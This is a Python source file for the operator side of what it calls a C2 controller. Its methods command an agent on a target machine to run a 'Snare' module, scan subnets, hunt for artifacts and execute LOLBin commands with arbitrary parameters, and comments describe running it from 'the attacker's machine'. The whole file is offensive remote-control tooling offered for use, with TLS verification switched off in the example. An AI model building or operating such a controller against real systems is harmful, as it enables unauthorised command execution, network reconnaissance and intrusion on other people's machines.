import requests
import json
import time

class C2Controller:
    """
    A controller for interacting with the C2 agent.
    """

    def __init__(self, target_url, token, verify=True):
        self.target_url = target_url
        self.headers = {
            'Authorization': f'Bearer {token}',
            'Content-Type': 'application/json'
        }
        self.verify = verify

    def _send_command(self, endpoint, data=None):
        """Helper to send a command to the agent."""
        url = f"{self.target_url}{endpoint}"
        try:
            if data:
                response = requests.post(url, headers=self.headers, data=json.dumps(data), verify=self.verify)
            else:
                response = requests.post(url, headers=self.headers, verify=self.verify)

            response.raise_for_status()
            return response.json()
        except requests.exceptions.RequestException as e:
            print(f"[!] Error communicating with agent: {e}")
            return None

    def run_snare(self):
        """Commands the agent to run the Snare module."""
        return self._send_command('/commands/run_snare')

    def scan_network(self, subnet):
        """Commands the agent to scan a subnet."""
        return self._send_command('/commands/scan_network', {'subnet': subnet})

    def find_artifacts(self):
        """Commands the agent to find artifacts."""
        return self._send_command('/commands/find_artifacts')

    def execute_lolbin(self, lolbin_name, params):
        """Commands the agent to execute a LOLBin command."""
        data = {'lolbin_name': lolbin_name, 'params': params}
        return self._send_command('/commands/execute_lolbin', data)

    def shutdown(self):
        """Commands the agent to shut down."""
        return self._send_command('/c2/shutdown')

if __name__ == '__main__':
    # Example usage:
    # This would be run from the attacker's machine to control the agent.
    # The agent would need to be running on the target machine.
    controller = C2Controller('https://127.0.0.1:8888', 'super-secret-dynamic-token', verify=False)

    # print("[*] Shutting down agent...")
    # shutdown_status = controller.shutdown()
    # print(json.dumps(shutdown_status, indent=4))
    pass
